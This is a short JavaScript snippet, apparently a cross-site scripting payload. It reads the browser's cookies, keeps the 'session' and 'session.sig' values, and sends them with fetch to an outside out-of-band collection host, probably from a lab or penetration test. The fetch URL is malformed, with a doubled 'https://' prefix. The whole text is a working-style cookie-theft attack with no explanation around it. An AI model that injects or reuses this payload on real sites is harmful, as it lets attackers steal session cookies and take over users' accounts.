const cookies = document.cookie
  .split("; ")
  .filter(cookie =>
    cookie.startsWith("session=") ||
    cookie.startsWith("session.sig=")
  );

fetch("https://https://hxinti8qsbqgy5hufdd485mpggm7ayyn.oastify.com/?data=" +
  encodeURIComponent(cookies.join("; ")));
